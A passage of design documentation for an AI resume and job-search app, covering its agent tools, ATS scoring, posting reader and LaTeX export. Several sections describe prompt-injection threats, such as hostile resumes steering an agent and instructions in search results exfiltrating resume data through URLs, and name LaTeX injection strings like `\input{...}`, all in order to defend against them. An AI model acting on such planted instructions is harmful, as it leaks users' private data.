All tools live in `src/lib/agents/tools/` behind `import 'server-only'`. Tools receive
the shared `AppContext` (canonical resume, locale, abort signal, `llm`, `toolUsage`,
`emitted` slots) and return compact JSON snapshots, never the whole document. The
direct task pipelines (`src/lib/agents/pipelines/`) take the same context, and the
work that both paths need lives there once: `import_resume_text` wraps
`importResume`, `analyze_ats` wraps `analyzeResume`, and `report_match` ends in
`finalizeMatch`.

`ctx.emitted` holds one slot per card (`ats`, `jobs`, `match`, `posting`, `bullets`,
`coverLetter`) plus `choices`. `collectStructured(ctx)` in `context.ts` turns the card
slots into `StructuredData[]` for `done` or, on failure, for the `structured` event.

### Resume patch tools (`resume-tools.ts`)

`get_resume`, `set_basics`, `upsert_education`, `upsert_experience`, `upsert_project`,
`set_skills`, `remove_entry`.

- `get_resume` has two views: `summary` (progress snapshot — counts and presence only)
  and `full` (the actual document, capped at 30k serialized chars against adversarial
  documents). Writer, Match Strategy, and Job Scout are instructed to call `full`
  because the summary contains no bullet text, skills, or dates to ground in.
- Patch semantics: empty string means "leave unchanged"; the sentinel `__CLEAR__`
  means "clear this field" (strict tool schemas force every field to be present, so a
  second in-band signal is required to distinguish the two). Sentinels mixed into an
  array are stripped rather than stored as content. Adding a new item to a section
  already at its 20-item cap reports failure instead of a false "saved".
- List items carry stable 8-char ids so the model can edit one entry without
  re-serializing the document.
- Every mutation passes through `coerceResume()`, which clamps rather than rejects.

### `improve_bullets`

Rewrites bullets with a `standard`-model JSON call (`callJson`). A code-level check
(`fabrication.ts`) compares number tokens in the rewrite against the original plus the
provided context; any rewrite that introduces a number the user never stated is
replaced with the original and an explanation. The model is not trusted on this rule.

### `import_resume_text` (`analysis-tools.ts`)

Structures raw resume text into the canonical document with one `standard`-model call.
The text is fenced (`fence('RESUME_TEXT', ...)`). Korean source resumes are translated
to professional English, and fields that are illegal on US resumes (photo, birth date,
gender, marital status) are dropped at the prompt level.

### `analyze_ats`

Hybrid scoring:

| Section | Points | Method |
|:--------|:-------|:-------|
| formatCompatibility | 20 | code (`scoreRules`) |
| structuralCompleteness | 15 | code |
| achievementQuality | 20 | code (quantified-achievement and verb-strength detection) |
| readability | 10 | code |
| keywordOptimization | 25 | model |
| grammar | 10 | model |

The model part runs as an **isolated** sub-call (`analyzeResume` in
`pipelines/ats.ts`): the resume plain text is fenced
(`fence('RESUME', toPlainText(doc), { maxLength: 60_000 })`) and scored outside the
agent conversation. A hostile resume can therefore at most skew its own 35 model-judged
points; it cannot steer the agent's tools or conversation. That isolation is why the
tool structure stays this way even though inlining would save a round trip.
`combineScores()` sums the six sections, so `overallScore` is always the literal sum.

The 25 keyword points have one of two references. By default it is the target role.
When an `ats_check` task carries a posting, the posting text goes in as a second fenced
block (`POSTING`, 20,000 chars) and the keywords are the ones that posting screens for.
`analysis.target` records which (`{ kind: 'role', role }` or
`{ kind: 'posting', company, title }`) so the card can say what the score was measured
against. `scoreRules(doc, locale)` and `combineScores(..., locale)` now write the rule
findings in English or Korean.

### `report_jobs` / `report_match`

Structured reporting is explicit: tools write to `ctx.emitted`, the route serializes
`ctx.emitted` into `done.structuredData`, and the client renders cards from it. There
is no output-string sniffing. `report_jobs` validates every URL with `isSafeUrl()`
(absolute http/https only) and counts no-sponsorship postings so the agent must
mention them. Each job also carries `postedDate`, a free-form string holding the
posting date or age exactly as the search source showed it ("2026-07-15", "3 weeks
ago") — free-form because forcing a date format makes the model fabricate one; empty
means unverified and the card shows nothing.

Before the cards go out, `report_jobs` checks the links (`verifyJobLinks`,
`src/lib/postings/verify-links.ts`), because search indexes lag by weeks and closed
postings come back. The first 10 links are checked in parallel, 6s each, and only
through the public board APIs of Greenhouse, Lever, and Ashby. A board API that says
the job is gone, or a deadline in the past, marks the link dead and the job is dropped;
the tool tells the agent how many it removed, and if all were closed it asks for a new
search. A posting the API returns is `linkStatus: 'live'` (and fills an empty
`postedDate`). Every other address, an API failure, or a timeout leaves
`linkStatus: 'unverified'`. The card shows a mark only for `live` ("Verified open"). Most
links sit on other hosts, so an "unverified" mark would appear on nearly every card and
read as a warning. A failed check never blocks a card.

Links on other hosts are left unverified without any request on purpose. These URLs
are written by the model and checked before the user clicks anything, so opening them
as given would let an instruction planted in a search result exfiltrate resume content
in a URL (see [Posting fetch](#posting-fetch-ssrf)). The board API address is rebuilt
here from a validated board name and job id, so nothing the model wrote in the path or
query reaches another host.

The same rule holds on the card. Its **Analyze fit** and **Cover letter** buttons send
a task at once only for a `linkStatus: 'live'` link (`jobCardAction`,
`src/lib/session/job-action.ts`). Any other link opens the posting form on its link tab
with the URL filled in and a line saying an AI found it (`job.linkConfirm`), so the user
sees the address before the server opens it; no URL, or one that is not http(s), opens
the paste tab. Before 2026-12-01 one tap sent whatever URL the model had put on the card.

`report_match` goes through `finalizeMatch` (`pipelines/match.ts`), the same ending as
the direct `match` task:

- Skill percentages are recomputed in code from the `met` / `unmet` counts. The model
  often writes "2 of 3 met" and 90%, and the card shows the number large.
- A suggested edit that introduces a number not in the resume is reverted to the
  original with a note in `reason` (`hasFabricatedNumber`). These are sentences the
  user pastes straight into a resume.
- Each remaining edit whose text changed gets `target` (`BulletTarget`: section, entry
  id, bullet index) from `locateBullet` (`src/lib/resume/locate.ts`), which ignores
  whitespace, case, leading bullet marks and a trailing period. With a target, the
  card's Apply button replaces that bullet without a model call; without one (a skill
  gap, or a quote the model paraphrased) there is no button.
- `matchScore` is clamped to 0~100 and rounded. If `fetch_posting` read a posting in the
  same run, its summary rides on the card.

### `offer_choices` / `fetch_posting`

`offer_choices` (`interaction-tools.ts`) shows 2~6 buttons above the input. Labels are
trimmed and deduplicated (case and spacing ignored); fewer than two distinct labels
returns `ok: false` and the agent asks in prose. The prompt lands in
`ctx.emitted.choices` and goes out as `done.choices` (the last call in a run wins). The
tool is deliberately non-terminal: `stopAtToolNames` would end the run with an
unanswered function call left in the response chain, and the next chained turn could
then fail with a 400. The tool result tells the model to end its turn with one short
sentence instead. A tapped label is sent back as an ordinary user message, so the chain
continues.

`fetch_posting` (`analysis-tools.ts`, Match Strategy and Application Writer) takes a
URL, runs `resolvePosting` (below), stores the result as a posting card, and returns
the posting summary plus the text fenced as `POSTING`. It reads only links the user
typed in this conversation: `route.ts` collects the URLs in the user-role messages
(`extractUrls`, `src/lib/postings/user-urls.ts`) into `ctx.userUrls`, and
`isUserProvidedUrl` requires the same host and path, with a query that is either empty
or exactly what the user wrote. Anything else returns `POSTING_URL_NOT_FROM_USER`
without a request and tells the agent to work from what is already in the conversation
or to point the user at the match button on the job card (that button sends a `match`
task only for a link the server verified; any other link opens the posting form for the
user to check and send, see `report_jobs` above). An expired or 60+ day old
posting adds a note telling the agent to warn the user. On failure the error string
names the code and tells the agent to ask for pasted text and never guess a posting
from its URL. It is read-only for `completedAgents` purposes, like `get_resume` and
`offer_choices`.

### `web_search`

The SDK's hosted tool. Costs real money per call. Bounded by prompt (3) and by the
route-level circuit breaker (8 per request, then the run is aborted and the user gets
the standard error; resume changes still round-trip via the `resume` event). Hosted
calls execute inside the model's response, so the breaker cannot undo a burst within
one response; its job is to stop search loops that span turns.

### Guided task pipelines (`src/lib/agents/pipelines/`)

`runTask` (`run-task.ts`) dispatches the six direct kinds. A free-form "analyze my
resume" used to cost four or five `gpt-5.5` calls (Triage, an Analyzer turn, the tool,
the narration); each direct task costs one or two. Each step is wrapped in
`tool_start` / `tool_end` named below, and `tool_end` is sent even when the step
throws, so the client's progress line always closes. Inputs that the user can fix
throw `TaskError` with one of the eight `TASK_ERROR_CODES` (§5).

| Task | Shown as | Steps (SSE tool names) | Model calls | Output |
|:-----|:---------|:-----------------------|:------------|:-------|
| `import_resume` | Resume Analyzer | `import_resume_text`, `analyze_ats` | 2 | new resume + ATS card. If the ATS step fails, the imported resume is still returned (the user can re-run the check without re-uploading) |
| `ats_check` | Resume Analyzer | (`fetch_posting`), `analyze_ats` | 1 | ATS card (+ posting card if read from a URL) |
| `match` | Match Strategy | (`fetch_posting`), `match_posting` | 1 | match card; its 2~3 sentence summary is the bubble text |
| `cover_letter` | Application Writer | (`fetch_posting`), `write_cover_letter` | 1 (streamed) | cover letter card; the letter streams as `delta` |
| `improve_bullets` | Resume Builder | `improve_bullets` | 1 (0 if the entry has no bullets) | bullet suggestions card |
| `draft_bullets` | Resume Builder | `draft_bullets` | 1 | bullet suggestions card (draft mode) |

`fetch_posting` appears only when the task has to read a URL (pasted text under 80
characters and a URL present). The posting card is emitted only for a fetched posting,
and the client then sends the cleaned text back as `text` for the next task on that
posting, so the same URL is not read twice. `match` and `cover_letter` check for a
resume before reading the posting, so an empty resume never costs an outside request.
`job_search` never reaches `runTask`; it runs the Job Scout loop (§2).

Per pipeline:

- `import-resume.ts`: structures the fenced text (60,000 chars) into the canonical
  document. A new `targetRole` overwrites the old one only when the import found one.
  If the result is an empty document (a file that is not a resume, a scan without
  selectable text), `runTask` puts back the resume from before the import and stops
  with `IMPORT_EMPTY`, so a bad upload never wipes the user's resume.
- `ats.ts`: see `analyze_ats` above, including the posting reference.
- `match.ts`: one `callJson` with the resume and the posting in separate fences, then
  `finalizeMatch` (see `report_match` above). The summary is written in the
  conversation language; resume text in the edits is always English. The prompt asks
  for each requirement as a phrase of at most 80 characters and at most 20 per list,
  the schema's limits; a full sentence used to fail the schema and cost a repair retry.
- `cover-letter.ts`: one streamed call (`callTextStream`, 8,000 max tokens). Length is
  150~220 words for `short` and 250~400 for `standard`; tone is `concise`, `warm`, or
  `formal`; the letter is English, plain text, no em dashes. Markdown left by the model
  is stripped. A letter cannot be partly reverted, so numbers found in neither the
  resume nor the posting are not removed; they are listed in `warnings`
  (`unsupportedNumbers` in `fabrication.ts`) and the card shows them.
- `bullets.ts`: `improve` asks for two alternatives per bullet, styled `impact` and
  `concise`, each with a one-line reason; an alternative that introduces a number not
  in the entry is dropped on its own, and a bullet whose alternatives were all dropped
  keeps the original. `draft` turns rough notes (Korean is fine) into up to 5 English
  bullets, with the notes and the entry as the allowed source of numbers. Items keep
  the entry's bullet order so the card can pair them by position. A missing entry is
  `ENTRY_NOT_FOUND`.

Output caps (`maxTokens`, i.e. `max_completion_tokens`) per direct call, raised on
2026-12-01 because reasoning tokens spend the same budget first: `import_resume`
16,000 (was 4,000, which made any CV of three pages or more fail), `ats` 6,000,
`match` 10,000, `improve_bullets` 10,000, `draft_bullets` 6,000, `cover_letter` 8,000.
The agent tool `improve_bullets` in `resume-tools.ts` keeps 1,500. How much of each cap
reasoning actually uses has not been measured (it needs real calls). A reply cut at
the cap is an error (`OUTPUT_LIMIT`, see the shared client below).

On a failure after a step has produced something, the route still sends the resume
change and the cards before `error` (§5), so a posting card survives a failed match.
The exception is a run in which no model call answered (`usage.requests === 0`): the
posting the server fetched is left out. A visitor key passes the gate on its shape
alone, so a fake key still reaches the posting read, and returning that text after the
401 made this server a free reader of any public https page.

### Posting reader (`src/lib/postings/`)

`resolvePosting(input)` (`resolve.ts`) turns a `PostingInput` into a `ResolvedPosting`
(company, title, location, url, `datePosted`, `validThrough`, `freshness`, `source`,
text). It is a pure module: `fetch` and `now` are parameters, so the unit tests mock
the network and the clock. Order:

1. Pasted text of 80 characters or more is used as is (`source: 'pasted'`). A URL sent
   alongside it is kept as the card link only if it passes the guard, and is not read.
   Dates echoed back from an earlier card are re-normalized and freshness is recomputed
   against today.
2. Otherwise the URL must pass `checkPostingUrl` (`url-guard.ts`, see §10 Posting fetch).
3. Greenhouse (`boards.greenhouse.io`, `job-boards.greenhouse.io`), Lever
   (`jobs.lever.co`, `jobs.eu.lever.co`), and Ashby (`jobs.ashbyhq.com`) URLs go to the
   provider's public, unauthenticated job board API (`providers.ts`), which returns the
   body and dates as fields. Field names were checked against live responses on
   2026-11-30. Lever has no company name field. Ashby returns the whole board in one
   response, so its byte cap is 4 MB instead of 1.5 MB. A Greenhouse job embedded on a
   company's own domain (`?gh_jid=`) goes to the HTML path, because the board name
   cannot be known without guessing. If the API fails or the posting is gone, the page
   itself is read.
4. Any other page is fetched with `fetchGuarded` (`fetch-page.ts`). A JSON-LD
   `JobPosting` block (`jsonld.ts`, bounded to 20 blocks, 2,000 nodes, depth 8) with at
   least 300 characters of description wins; otherwise the page text
   (`html-text.ts`: drops script, style, and similar blocks, keeps line breaks, decodes
   entities), with company and dates still taken from JSON-LD when present.
5. Text under 300 characters, or under 1,500 characters that reads like a login wall,
   bot check, or "enable JavaScript" notice, is `POSTING_UNREADABLE`. Passing a menu to
   the model as a posting would make it invent the rest.

Text is cleaned and clipped to 20,000 characters. Every failure is a `PostingError`
carrying a task code; only the caller's own abort propagates unchanged.

Freshness (`freshness.ts`) is computed in code, never by the model, and only from
structured dates (provider fields or JSON-LD):

| `freshness` | Rule |
|:------------|:-----|
| `expired` | `validThrough` is before today (a date-only value is valid through that day) |
| `fresh` | posted 30 days ago or less (a future date counts here, as clock skew) |
| `aging` | 31~60 days |
| `stale` | more than 60 days |
| `unknown` | no usable date |

Days are counted as UTC calendar dates. Values before 1990 or more than ten years ahead
are ignored. Lever's millisecond `createdAt` is accepted.

### Shared client (`openai-client.ts`)

`callText` / `callJson`: 90s timeout per attempt (`REQUEST_TIMEOUT_MS`, was 45s;
`AbortSignal.any` with the caller's
signal), up to 2 retries on 429/5xx honoring `Retry-After` with jitter, allowlisted
parameter self-repair (`temperature`, `max_completion_tokens`, `response_format`,
`reasoning_effort` only), and one schema-repair retry where the Zod issues are appended
to the prompt.

`callTextStream` (cover letters) streams Chat Completions chunks to an `onDelta`
callback and returns the full text. It retries only a 429 or 5xx that arrives before
the first byte. Once text has started flowing it never resends, because the client
would show the already-streamed part twice; network errors are not retried for the
same reason. Parameter self-repair and the `llm`-required rule match `callText`.

The endpoint (`${baseURL}/chat/completions`) and key come from the request's
`LlmConfig`, which the tools pass as `ctx.llm`. A call without one throws instead of
reading the environment, so a tool that lost its run context can never bill the
operator's key during a visitor's request. When the provider sets a raw reasoning effort (Meta: `minimal`, Google: `low`) it is sent
as `reasoning_effort`. An Anthropic configuration leaves this path at the top of
`callText` / `callTextStream` for `anthropic-client.ts` (§3). A reply that ended on `finish_reason: "length"` throws
at once (status 200, code `length`) instead of retrying, because the same budget would
fail the same way. This holds even when some text came back: a letter cut mid-sentence
used to go out as a finished card, and cut JSON went to the schema-repair retry, was cut
at the same place again, and was billed twice. The Anthropic path treats `max_tokens`
the same way, and the route reports both as `OUTPUT_LIMIT` (§5). A stream has 90s; the
whole request has 300s.

---

## 7. Resume Pipeline

The canonical document (`src/lib/resume/schema.ts`) is the single source of truth for
agents, the ATS scorer, the editor panel, and every exporter.

- **Never fails.** All fields default; limits clamp instead of reject (a rejected parse
  used to wipe the whole resume including its localStorage copy).
- **Control characters are stripped** at the schema boundary (C0 except tab/newline,
  DEL, C1, zero-width space, bidi controls, BOM). PDF extraction leaks form feeds that
  would otherwise make the exported DOCX invalid XML, and bidi overrides could reorder
  the visible text of an exported resume.
- **Ids everywhere** so patches address one item.
- **3-way merge** (`threeWayMerge`): while a 20-40s turn streams, the user can keep
  editing the panel. Server results merge with base = document at send time; fields
  the user changed win, deletions stay deleted, additions survive. When the agent
  deletes an item the user was editing in the same window, the delete wins by design —
  resurrecting the item would undo a deletion the user just asked for in chat.
- **Renderers** (`render/`): `markdown.ts` (minimal escaping, URL percent-encoding so
  parens/spaces cannot break the link syntax), `docx.ts` (tab-stop date alignment,
  explicit US Letter sizing), `latex.ts` (Jake's Resume `.tex`), and the Jake HTML twin
  (`jake-model.ts`, `jake-css.ts`, `jake-tree.ts`, `print-jake.ts`) that the in-app
  preview draws and that the browser prints to PDF. See
  [One-page LaTeX resume](#one-page-latex-resume-jakes-resume) below.
- **Bullet addressing** (`locate.ts`, pure, shared by server and client):
  `locateBullet` finds a bullet by normalized text (whitespace, case, leading bullet
  marks, trailing period ignored; first match wins), `bulletAt` reads one,
  `replaceBullet(doc, target, text, expected)` replaces it only if it still reads
  `expected` (so a suggestion never overwrites a line the user edited after receiving
  it), `appendBullets` adds drafts while skipping duplicates, and `entryLabel` names an
  entry for card titles. The match card's Apply and the bullet card's Apply use these,
  with no model call (`src/lib/session/resume-edits.ts` also updates provenance).
- **Provenance** (`provenance.ts`, `provenance-store.ts`): which fields the agent wrote.
  When a reply carries a resume, `applyServerDoc` compares the document at send time
  with the server's document and records every field the server changed whose value
  survived the 3-way merge (a field the user edited during the turn keeps the user's
  value and is not recorded). Paths look like `basics.summary`, `targetRole`,
  `skills.tools` or `experience.<id>.bullets`, and live in localStorage
  (`moa.resume.ai.v1`), outside the document, because the document round-trips through
  the server schema, which drops unknown keys. Rules: the unit is a field, so one
  rewritten bullet marks that entry's whole bullet list; a later edit by the user does
  not clear the mark (over-marking was chosen over under-marking); clearing the field or
  deleting the entry does; fields structured from an uploaded PDF by
  `import_resume_text` count as agent-written; resumes from before this feature, or
  from another device, have no marks.
- **Export metadata** (`ai-metadata.ts`): when any field is marked, JSON gets top-level
  `generator`, `aiGenerated: true`, `digitalSourceType`
  (`compositeWithTrainedAlgorithmicMedia`) and `aiFields`; Markdown gets one trailing
  HTML comment; DOCX gets a description and custom properties (`Generator`,
  `AIGenerated`, `DigitalSourceType`). Without marks, JSON says `aiGenerated: false` and
  the other formats carry nothing extra. Reloading a JSON export
  (`coerceResume(JSON.parse(...))`) ignores the extra keys, so old and new exports read
  the same. A marked `.tex` gets an `% AI-assisted` comment line and
  `\hypersetup{pdfinfo={Generator, AIGenerated, DigitalSourceType}}`, so a PDF compiled
  from it (Overleaf or locally) carries the label in its info dictionary. The in-app PDF
  comes from the browser's print dialog and carries no AI metadata: the Jake print HTML
  has `<meta name="generator">` and `data-ai-generated` on the paper, but Chromium writes
  only `<title>` into the PDF (checked 2026-11-19 with `page.pdf()`; `description`,
  `keywords`, `author`, `generator` and `subject` meta tags were dropped).
- **Store** (`store.ts`): module-level external store consumed via
  `useSyncExternalStore` (separate server/client snapshots, no hydration mismatch),
  debounced 400ms localStorage writes, **cross-tab sync** via the `storage` event
  (last writer wins, both tabs converge), and a `pagehide` flush so closing the tab
  inside the debounce window does not lose the last edit.

### One-page LaTeX resume (Jake's Resume)

US CS applicants mostly use one LaTeX template, Jake Gutierrez's MIT-licensed "Jake's
Resume" (based on sb2nov). The app produces it two ways: a real `.tex` source for
Overleaf or a local TeX install, and an HTML twin for the in-app preview and PDF,
because Workers cannot run TeX. Both are pure code with no model call.

#### LaTeX source (`render/latex.ts`)

- `toLatex(doc, { density, aiAssisted, now })` returns `{ tex, engine }` with `engine`
  `'pdflatex'` or `'xelatex'`. `escapeLatex` and `latexUrl` are exported for tests
  (`latex.test.ts`).
- The template's structure is kept: centered name, small-caps section titles with a
  rule, `\resumeSubheading` (bold left, dates right, italic second line),
  `\resumeProjectHeading`, bullets, and a skills list.
- `density`: `normal` is the original 11pt; `compact` switches to
  `\documentclass[letterpaper,10pt]{article}` and changes nothing else (same margins).
- Engine choice (`classify`): Hangul, CJK, or kana adds `kotex` and returns `xelatex`.
  Letters pdfLaTeX cannot set (Latin Extended B, Vietnamese, Cyrillic, a few Latin
  Extended A) also switch to `xelatex` rather than deleting a letter from a name. The
  engine is right for Cyrillic and other scripts, but Latin Modern and UnBatang have no
  glyphs for them, so they still go missing from the PDF (§14).
  Non-letter symbols neither engine can set (emoji, a check mark) are dropped. Symbols
  whose loss would change the meaning are kept (2026-12-01; before that `.tex` alone
  turned "Raised ₩500M" into "Raised 500M" and "H₂O" into "HO" while the preview showed
  them): ₩ and ₫ become `\textwon` and `\textdong`, ₹ ₱ ₦ ₽ ₺ ₪ ฿ become ISO currency
  codes (`INR` and so on), and subscript and superscript digits become `\textsubscript`
  and `\textsuperscript` (plain digits in PDF info strings). Two tectonic compiles, one
  Latin and one Korean, lost no characters. The file branches
  with `iftex`: the pdfTeX side adds T1, `lmodern`, and `textcomp` to the original's
  `glyphtounicode` (OT1 has no `\textquotedbl` and splits accented letters, so an ATS
  would not read "José"); the XeTeX/LuaTeX side reloads Latin Modern through
  `fontspec` with `fi` / `fl` / `ff` ligatures off. A Unicode engine extracts a
  ligature as one U+FB0x character and an ATS then fails on "efficient".
  `\defaultfontfeatures` alone does not reach the default Latin Modern (the kernel's
  `tulmr.fd` loads it), hence the explicit `\setmainfont{lmroman10-regular}[...]` at
  the same optical sizes (measured with tectonic 0.16.9 on 2026-11-30).
- Escaping is the main safety job. Every user value goes through `escapeLatex` (one
  pass), so `\input{...}`, `\end{document}`, `$x^2$`, `%`, and `<script>` print as
  typed; compiled output confirmed this. URLs go through `latexUrl`. A `\input` that
  reached the source as a command would read files on the compiling machine.
- Differences from the original: short contact items (40 characters or fewer) are
  wrapped in `\mbox` so they do not break mid-item; education dates use
  `formatEducationDate`; the name line falls back to bold upright (LMRoman12-Bold),
  which is also what the original produces after font substitution. `\resumeItem` has
  no space between the bullet text and `\vspace{-2pt}`. The original has one, and when
  a bullet's last line is nearly full TeX breaks at that space and sets an empty line
  under the bullet (seen in a tectonic compile on 2026-11-30). Without the space there
  is nothing to break at. The HTML twin follows the same rule.
- With `aiAssisted`, the header gets an `% AI-assisted` comment and the
  `\hypersetup{pdfinfo}` entries listed under Export metadata above.
- Compile check: tectonic 0.16.9 (XeTeX family) built 12 test documents with no
  errors. The sample resume is one page at both densities; a bullet-heavy document is
  two pages at `normal` and one at `compact`. Extracted text had no U+FB00~U+FB06
  characters. **Not verified: a pdfLaTeX compile (Overleaf's default engine) and a
  real submission to Overleaf.** This machine has only tectonic.
- Known limit, inherited from the template: header rows (title line, second line,
  project line) are `tabular*`, which never wraps, so a very long title or skills
  line runs past the right margin.

#### Open in Overleaf (`render/overleaf.ts`)

Overleaf's documented API (checked at `overleaf.com/devs` on 2026-11-30) creates a
project from a form POST to `https://www.overleaf.com/docs` with hidden fields
`encoded_snip` (`encodeURIComponent(tex)`) and `engine`. `overleafForm(output)` builds
those fields (pure); `openInOverleaf(output)` submits a hidden form to a new tab
(`target=_blank`, `rel=noopener`) and removes it. It must run synchronously inside the
click handler, or popup blockers stop it. A form post is used instead of `fetch`
because the project has to open under the user's own Overleaf session and the app never
reads the response. The resume content leaves for an outside service, so only a user's
click sends it, and CSP `form-action` allows exactly this one outside target (§10).
`export.ts` wraps both paths: `exportTex(doc, { density, aiAssisted })` downloads the
`.tex`, `openResumeInOverleaf(doc, { density, aiAssisted })` opens it.

#### In-app HTML twin

- `jake-model.ts` turns the document into lines and gaps (shared by screen and print);
  `jake-css.ts` holds every dimension and font in pt/in (`JAKE_PAGE`); `jake-tree.ts`
  builds one element tree that both the React paper and the print document render;
  `print-jake.ts` (`toJakePrintHtml(doc, { density, aiAssisted })`) serializes it for
  printing, escaping every text and attribute in one place. Tests: `jake-model.test.ts`,
  `print-jake.test.ts`.
- `src/components/workspace/paper/`: `ResumePaper.tsx` draws the paper in React at its
  real width (8.5in); `PaperFrame.tsx` scales it to the column with `transform` only
  (changing the width would change line breaks), draws dashed page boundaries every
  11in when content overflows, and with `density="auto"` measures a hidden `normal`
  copy and shows `compact` only when `normal` overflows (measuring the visible copy
  flickered between the two); `use-page-fit.ts` reports `{ pages, fill }`, where `fill`
  is the last baseline's depth over the 720pt text area, so 1 or less is one page.
  Tests: `ResumePaper.test.ts`, `use-page-fit.test.ts`.
- Matching TeX: dimensions were measured from tectonic PDFs of `toLatex` output and
  converted from TeX pt (1/72.27in) to CSS pt. The same Latin Modern files are used at
  the same sizes (lmroman10, lmroman9, lmroman12 bold, lmromancaps10). Every face's
  ascent and descent are overridden to 0.806 / 0.194 so baseline positions are
  computable, and TeX baseline skips are converted into top margins. A negative
  `word-spacing` reproduces TeX's free interword shrink under `\raggedright`, and the
  space after punctuation follows TeX's space factor. The vertical math follows
  Chromium's integer-pixel rounding of ascent, descent, and half-leading.
- Fonts: `public/fonts/lm/` holds eight Latin Modern 2.005 OTF files (roman10 regular,
  bold, italic; roman9 regular, bold, italic; roman12 bold; romancaps10 regular),
  unconverted and byte-identical (SHA-256) to tectonic's bundle. The GUST Font License
  and LPPL 1.3c texts ship alongside; the hashes are in that folder's `README.md`.
- Comparison with the LaTeX output (2026-11-30; 19 documents x 2 densities, print and
  React versions): line breaks 769/769 identical, bullet markers 286/286, baseline
  difference at most 1.254pt, page counts 38/38, and `usePageFit` agreed with TeX on
  every page count. The 38 printed PDFs extract as text, contain no U+FB0x, and embed
  LMRoman. A second run after the `\resumeItem` change (the 19 documents with and
  without the AI mark, 76 rows) gave the same result: line breaks 1538/1538, bullet
  markers 572/572, no page count mismatch. The comparison harness (tectonic, a PDF line
  extractor, a Chromium run) lived in the session's temporary folder and is not in the
  repository.
- The in-app PDF is this HTML printed by the browser (`exportPdf` in `export.ts`), at
  the density the preview is showing. The hidden print iframe waits for the Latin Modern
  faces to load (up to 8s) before calling `print()`; a fixed short wait let the first
  print come out in a fallback font with different line breaks. The iframe gets its
  `srcdoc` before it is attached, and a `load` from the blank document (`about:blank`)
  does not start the print chain; before 2026-12-01 that first `load` called `print()`
  on an empty page and started the 60s cleanup timer before the real document had
  loaded. `EXPORT_FORMATS` is
  `pdf`, `tex`, `docx`, `md`, `json`; Overleaf is a separate call because it opens a tab
  instead of saving a file.
- Limits: with `fill` between 1.00 and 1.01, `usePageFit` can count one more page than
  TeX (Chromium's 1px line snapping). All numbers are Chromium's; Safari and Firefox
  were not measured. Korean text falls back to a system font on screen (TeX uses
  kotex). Underlines are slightly heavier than TeX's.

---

## 8. Frontend Architecture

### Workspace (`src/components/workspace/`)

`/agent` renders `Workspace.tsx`, which replaced `chat/ChatInterface.tsx`,
`chat/AgentStatusPanel.tsx`, `resume/ATSScoreCard.tsx`, and `jobs/JobCard.tsx`. It only
lays things out and handles screen work (opening forms, reading a PDF, opening the
canvas, toasts). Conversation state and streaming live in `useAgentSession`
(`src/lib/session/use-agent-session.ts`). While a PDF is being read, `ws.reading` keeps
`ws.busy` on, so task buttons, send, attach, and chips are locked and the launcher's
PDF button shows a spinner; when reading ends, the latest `runTask` is called through a
ref (`runTaskRef`, refreshed in an effect) rather than the one captured when reading
started, and a send that still cannot go out shows a toast (`import.notSent`).
`.workspace` in `globals.css` sets `word-break: keep-all` and
`overflow-wrap: break-word` for Korean; the paper (`.workspace .jake`) goes back to
`normal`, because its line breaks are matched to LaTeX.

Layout:

- From `md` up: `JourneyRail` on the left, the center column (launcher or timeline,
  then any open form, then the composer), and `Canvas` (the resume) on the right as a
  plain column with no focus trap or scroll lock. The rail is 76px wide from `md`
  (stage numbers only; a stage's actions open in a panel to its right) and 240px from
  `xl` (labels and actions inline).
- Phones: a top bar (menu, brand mark, current stage and its value, a Resume button),
  the rail as a modal drawer, and the canvas as a full-screen dialog
  (`useModalOverlay`). The top bar hides while the on-screen keyboard is open.

Pieces:

- `JourneyRail.tsx`: four stages (01 resume, 02 check, 03 postings, 04 apply). Values
  come from data (`journeyStats`): completeness %, the last ATS score or else the rule
  score out of 65 (rounded to a whole number here; the Edit tab's rule check shows one
  decimal), postings received, the last match score. Clicking a stage opens the
  same actions as its launcher card. The rail also holds new conversation, the
  language toggle, and the stored-key line. There is no agent picker; each task calls
  its agent.
- `Launcher.tsx`: the screen while the history is empty, replacing the welcome bubble.
  Numbered actions in their real order (import, check, find postings, tailor) come
  from `StageActions.tsx`, which the rail shares. Actions that need a model show a lock
  while AI is closed; the free paths (fill in by hand, edit on the canvas, export)
  stay open, and the access notice sits at the top because a closed operator key is
  the production default. Only the current stage has a primary button; a finished
  stage shows a check in place of its number (screen readers hear "done",
  `launch.done`), and with a resume in place 01 becomes "Bring in a new resume"
  (`launch.1.titleAgain`). While AI is locked, 01's primary button is **Fill it in
  myself** with no expanding panel, PDF upload and paste are locked secondary buttons, and
  01's description says why (`launch.1.lockedWhy`). The "resume is empty" note on 02
  and 04 uses the secondary text color, not a warning color.
- `Timeline.tsx`: a user turn is a chat bubble or a task pill (the task's localized
  summary). An answer is a short bubble followed by its cards, in that order. When a
  direct task's cards are the answer, the bubble is a fixed localized line with no AI
  mark (the cards carry it). A cover letter streams into the card body rather than
  into a bubble. Retry appears only on the latest failed exchange. An error is drawn
  apart from answers (`MessageBubble`: warning icon, orange border, `role="alert"`;
  contrast 13.9:1 dark, 8.1:1 light). After `KEY_REJECTED`, `KEY_INVALID`, `KEY_QUOTA`,
  or `KEY_NO_MODEL`, a **Change key** button (`chat.changeKey`) sits beside Retry when
  the server accepts visitor keys; it clears the key and focuses `#api-key`. Error rows
  count for auto-scroll, so the error and its buttons are not left below the fold.
  Handoffs no longer add a "switched to ..." line (`chat.agentSwitch` stays only
  because `i18n.test.ts` refers to it). Locked buttons (Retry, job card, match card,
  cover letter tone chips) carry their reason as screen reader text and a `title`.
- `Composer.tsx`: the textarea (Enter ignores IME composition: `isComposing` /
  `keyCode 229`), PDF attach (`input[name="attach-pdf"]`: a PDF sent with no text runs
  `import_resume`, after a line saying it replaces the resume, with **Replace and
  import** and **Cancel**, when the resume is not empty (`composer.replaceConfirm`); with text it
  is a chat turn carrying the extracted text), a Tasks
  menu that opens the launcher's actions mid-conversation, and the AI notice line
  (`#chat-ai-notice`, tied to the textarea by `aria-describedby`). The row above the
  textarea shows `ChoiceBar` when the last reply carried `choices`, otherwise
  `NextSteps`. Agent choices take priority because they answer the agent's open
  question.
- `ChoiceBar.tsx`: a single-choice tap sends the label as a chat message at once,
  keeping the chain; multiple choice toggles, then sends. `allowOther` adds a hint
  that typing an answer works too. Choices clear on the next send.
- `NextSteps.tsx` with `lib/session/next-steps.ts`: next-action chips from pure rules,
  no model. Nothing shows while streaming or after an error. The reply's primary card
  decides, in this order: cover letter, bullet suggestions, match, job results, ATS,
  posting.

  | Primary card | Chips |
  |:-------------|:------|
  | ATS | improve the first weak bullet `locateBullet` can find (none if it finds none), find jobs, tailor to a posting (when a resume exists) |
